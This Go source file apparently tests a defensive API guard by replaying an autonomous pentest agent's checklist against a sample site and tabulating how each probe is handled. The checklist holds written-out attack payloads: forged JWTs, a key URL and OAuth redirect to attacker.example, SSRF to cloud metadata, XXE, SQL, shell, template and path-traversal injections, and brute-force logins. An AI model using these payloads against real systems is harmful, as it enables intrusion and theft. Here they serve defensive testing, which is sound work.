package lab

import (
	"encoding/base64"
	"fmt"
	"runtime"
	"strings"
	"sync"
	"time"
)

// check is one item of the list that a penetration-testing agent works through.
type check struct {
	name  string
	steps []Step
}

func jwt(header, payload, signature string) string {
	e := base64.RawURLEncoding.EncodeToString
	return "Bearer " + e([]byte(header)) + "." + e([]byte(payload)) + "." + signature
}

// checklist follows the usual phases of a test of an API: find it, understand
// its tokens, try the records and functions of others, then every kind of input.
func checklist() []check {
	const agent = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36"
	h := func(more ...string) map[string]string { return from(agent, more...) }
	js := h("Content-Type", asJSON)
	get := func(path string, more ...string) Step { return Step{Method: "GET", Path: path, Headers: h(more...)} }
	post := func(path, body string) Step { return Step{Method: "POST", Path: path, Headers: js, Body: body} }
	as := func(user string, s Step) Step { s.Session = user; return s }
	times := func(n, gap int, s Step) Step { s.Repeat, s.GapMS = n, gap; return s }
	some := func(name string, s ...Step) check { return check{name, s} }
	// words are paths or names that nobody else asks for.
	words := func(n, gap int, make func(word string) Step) (out []Step) {
		for i := range n {
			s := make(fmt.Sprintf("%c%c-list", 'a'+i%26, 'a'+i/26))
			s.GapMS = gap
			out = append(out, s)
		}
		return out
	}
	const user = `{"sub":"7","role":"admin","exp":4102444800}`
	aliases, deep := "", ""
	for i := range 60 {
		aliases += fmt.Sprintf(" a%d: product(id: %d) { title }", i, i)
		deep += "{ owner "
	}
	return []check{
		some("discovery: API description files", get("/swagger.json"), get("/openapi.json"), get("/api-docs"), get("/v2/api-docs"), get("/swagger-ui.html"), get("/api/swagger.json"), get("/v3/api-docs"), get("/graphiql"), get("/redoc"), get("/api/docs"), get("/.well-known/openapi.json"), get("/api/openapi.yaml")),
		some("discovery: guessing paths, two a second", words(60, 500, func(w string) Step { return get("/api/v1/" + w) })...),
		some("discovery: guessing paths, one in ten minutes", words(30, 600_000, func(w string) Step { return get("/api/v1/" + w) })...),
		some("discovery: guessing parameters", words(90, 500, func(w string) Step { return get("/api/v1/products?" + w + "=1") })...),
		some("discovery: GraphQL introspection", post("/graphql", `{"query":"query IntrospectionQuery { __schema { queryType { name } types { name fields { name args { name } } } } }"}`)),
		some("discovery: GraphQL introspection, trimmed", post("/graphql", `{"query":"{ __schema { types { name } } }"}`)),
		some("token: no signature", get("/api/v1/admin/stats", "Authorization", jwt(`{"alg":"none","typ":"JWT"}`, user, ""))),
		some("token: no signature, odd spelling", get("/api/v1/admin/stats", "Authorization", jwt(`{"alg":"nOnE"}`, user, ""))),
		some("token: signature removed", get("/api/v1/admin/stats", "Authorization", jwt(`{"alg":"RS256","typ":"JWT"}`, user, ""))),
		some("token: path in the key id", get("/api/v1/admin/stats", "Authorization", jwt(`{"alg":"HS256","kid":"../../../../dev/null"}`, user, "c2lnbmF0dXJlLXNpZ25hdHVyZQ"))),
		some("token: SQL in the key id", get("/api/v1/admin/stats", "Authorization", jwt(`{"alg":"HS256","kid":"x' UNION SELECT 'k"}`, user, "c2lnbmF0dXJlLXNpZ25hdHVyZQ"))),
		some("token: key from another host", get("/api/v1/admin/stats", "Authorization", jwt(`{"alg":"RS256","jku":"https://attacker.example/keys.json"}`, user, "c2lnbmF0dXJlLXNpZ25hdHVyZQ"))),
		some("OAuth: redirect to another host", get("/oauth/authorize?client_id=web&response_type=code&redirect_uri=https://attacker.example/cb")),
		some("GraphQL: a change through GET", get("/graphql?query=mutation%7BdeleteUser(id:1)%7Bid%7D%7D")),
		some("GraphQL: many operations in one request", post("/graphql", "["+strings.TrimSuffix(strings.Repeat(`{"query":"mutation { login(email:\"a@example.com\", password:\"guess\") { token } }"},`, 40), ",")+"]")),
		some("GraphQL: sixty aliases", post("/graphql", `{"query":"{`+aliases+` }"}`)),
		some("GraphQL: deep nesting", post("/graphql", `{"query":"{ product `+deep+"{ id }"+strings.Repeat(" }", 60)+` }"}`)),
		some("records: counting up", as("user70", times(6, 30_000, get("/api/v1/orders/9{i}")))),
		some("records: other users, slowly", as("user71", times(4, 900_000, get("/api/v1/users/4{i}")))),
		some("records: second account replays the first", as("user72", get("/api/v1/orders/701")), as("user73", get("/api/v1/orders/701")), as("user72", get("/api/v1/orders/702")), as("user73", get("/api/v1/orders/702"))),
		some("functions: administrator pages as a user", as("user74", get("/api/v1/admin/stats")), as("user74", get("/api/v1/admin/users")), as("user74", get("/api/v1/admin/settings")), as("user74", get("/api/v1/admin/export")), as("user74", get("/api/v1/admin/logs")), as("user74", get("/api/v1/admin/roles")), as("user74", get("/api/v1/admin/config")), as("user74", get("/api/v1/admin/tokens"))),
		some("functions: every HTTP method", Step{Method: "PUT", Path: "/api/v1/products/3", Headers: js, Body: `{"title":"x"}`}, Step{Method: "DELETE", Path: "/api/v1/products/3", Headers: h()}, Step{Method: "PATCH", Path: "/api/v1/products/3", Headers: js, Body: `{"title":"x"}`}, Step{Method: "TRACE", Path: "/api/v1/products/3", Headers: h()}),
		some("functions: method hidden in a header", Step{Method: "POST", Path: "/api/v1/products/3", Headers: h("X-HTTP-Method-Override", "DELETE")}),
		some("input: operator instead of a password", post("/api/v1/login", `{"email":"admin@example.com","password":{"$gt":""}}`)),
		some("input: XML instead of JSON", Step{Method: "POST", Path: "/api/v1/orders", Headers: h("Content-Type", "application/xml"), Body: `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r>&x;</r>`}),
		some("input: address of the server itself", as("user75", post("/api/v1/webhooks", `{"url":"http://127.0.0.1:6379/"}`))),
		some("input: cloud credentials", as("user75", post("/api/v1/webhooks", `{"url":"http://[::ffff:a9fe:a9fe]/latest/meta-data/"}`))),
		some("input: callback host of a testing tool", as("user75", post("/api/v1/webhooks", `{"url":"http://c2b1x9k3a7.oast.fun/hook"}`))),
		some("input: the same parameter twice", get("/api/v1/products?role=user&role=admin")),
		some("input: field that makes an administrator", as("user76", Step{Method: "PATCH", Path: "/api/v1/users/me", Headers: js, Body: `{"name":"A","is_admin":true}`})),
		some("input: SQL, first probe with one quote", get("/api/v1/report?sort=%27")),
		some("input: SQL, answers differ", get("/api/v1/products?page=1+AND+1=1"), get("/api/v1/products?page=1+AND+1=2")),
		some("input: SQL, answer comes late", get("/api/v1/products?page=1%27%3BSELECT+pg_sleep(5)--")),
		some("input: template", get("/search?q=%7B%7B7*7%7D%7D")),
		some("input: shell", get("/search?q=%3Bid")),
		some("input: file", get("/search?q=..%2F..%2F..%2Fetc%2Fpasswd")),
		some("input: script", get("/search?q=%3Csvg%20onload%3Dalert(1)%3E")),
		some("logic: negative amount", as("user77", post("/api/v1/orders", `{"product_id":3,"amount":-1,"message":"x","gift":false}`))),
		some("logic: price of one unit", as("user77", post("/api/v1/orders", `{"product_id":3,"amount":0.01,"message":"x","gift":false}`))),
		some("trust: pretends to be the server", get("/api/v1/admin/stats", "X-Forwarded-For", "127.0.0.1", "X-Real-IP", "127.0.0.1")),
		some("trust: another address each time", get("/api/v1/login", "X-Forwarded-For", "10.1.1.1"), get("/api/v1/login", "X-Forwarded-For", "10.1.1.2"), get("/api/v1/login", "X-Forwarded-For", "10.1.1.3"), get("/api/v1/login", "X-Forwarded-For", "10.1.1.4")),
		some("trust: four spellings of one path", get("/api/v1/admin/stats/"), get("/Api/v1/admin/stats"), get("/API/v1/admin/stats"), get("//api/v1/admin/stats"), get("/api/v1/admin/./stats"), get("/api/v1/admin/stats;x=1")),
		some("trust: address in another header", get("/", "X-Original-URL", "/api/v1/admin/stats")),
		some("exposure: ten thousand rows", get("/api/v1/products?page=1&limit=10000")),
		some("secrets: configuration files", get("/.git/config"), get("/.env")),
		some("login: twelve passwords for one account", times(12, 20_000, post("/api/v1/login", `{"email":"admin@example.com","password":"guess{i}"}`))),
		some("announces itself", get("/", "User-Agent", "Security-Assessment/1.0 (engagement=example-17)")),
	}
}

// Finding is what became of one item of the checklist.
type Finding struct {
	Name     string
	Requests int
	First    int    // number of the first refused request, 0 when none was
	Outcome  string // refused, decoy, withheld, recorded or missed
}

// Drill works through the checklist of an autonomous pentest agent. Every item
// starts from an ordinary day on the sample site and with a visitor who has no
// history, which is the best case for the attacker.
func Drill() ([]Finding, error) {
	list := checklist()
	out, errs := make([]Finding, len(list)), make([]error, len(list))
	var wg sync.WaitGroup
	free := make(chan struct{}, max(1, runtime.GOMAXPROCS(0)-1))
	for i, c := range list {
		wg.Add(1)
		go func() {
			defer wg.Done()
			free <- struct{}{}
			defer func() { <-free }()
			out[i], errs[i] = c.run()
		}()
	}
	wg.Wait()
	for _, err := range errs {
		if err != nil {
			return nil, err
		}
	}
	return out, nil
}

func (c check) run() (Finding, error) {
	f := Finding{Name: c.name, Outcome: "missed"}
	l, err := New("enforce", App(), nil)
	if err != nil {
		return f, err
	}
	l.WarmUp()
	l.Clock.Advance(time.Hour)
	count := &l.Guard.Count
	decoys, withheld, observed := count.Decoys.Load(), count.Withheld.Load(), count.Observed.Load()+count.Slowed.Load()
	codes := Scenario{ID: "drill", Steps: c.steps}.run(l.ip, func(ip, session, method, target string, h map[string]string, body string) (int, string) {
		w := l.Do(ip, session, method, target, h, body)
		return status(w), w.Body.String()
	}, l.Clock.Advance)
	f.Requests, f.First = len(codes), firstRefused(codes)
	switch {
	case count.Decoys.Load() > decoys:
		f.Outcome = "decoy"
	case count.Withheld.Load() > withheld:
		f.Outcome = "withheld"
	case count.Denied.Load()+count.Blocked.Load() > 0 && f.First > 0:
		f.Outcome = "refused"
	case count.Observed.Load()+count.Slowed.Load() > observed:
		f.Outcome = "recorded"
	}
	return f, nil
}

var outcomes = map[string]string{
	"decoy":    "Gets an invented file. Using its key later gives the agent away",
	"withheld": "The answer is replaced, because it shows that the probe worked",
	"recorded": "Forwarded and recorded. It adds to the suspicion about this visitor",
	"missed":   "**Not noticed**",
}

// DrillMarkdown is the report of a drill.
func DrillMarkdown(list []Finding) string {
	var b strings.Builder
	n := map[string]int{}
	for _, f := range list {
		n[f.Outcome]++
	}
	fmt.Fprintf(&b, "%d checks: %d refused, %d answered with a decoy or a replaced page, %d recorded, %d not noticed.\n", len(list), n["refused"], n["decoy"]+n["withheld"], n["recorded"], n["missed"])
	phase := ""
	for _, f := range list {
		p, name, _ := strings.Cut(f.Name, ": ")
		if name == "" {
			p, name = "other", f.Name
		}
		if p != phase {
			phase = p
			fmt.Fprintf(&b, "\n| %s%s | Requests | What Tameng does |\n|---|---|---|\n", strings.ToUpper(p[:1]), p[1:])
		}
		does := outcomes[f.Outcome]
		if f.Outcome == "refused" {
			does = "Refused at once"
			if f.First > 1 {
				does = fmt.Sprintf("Refused from request %d", f.First)
			}
		}
		fmt.Fprintf(&b, "| %s%s | %d | %s |\n", strings.ToUpper(name[:1]), name[1:], f.Requests, does)
	}
	return b.String()
}
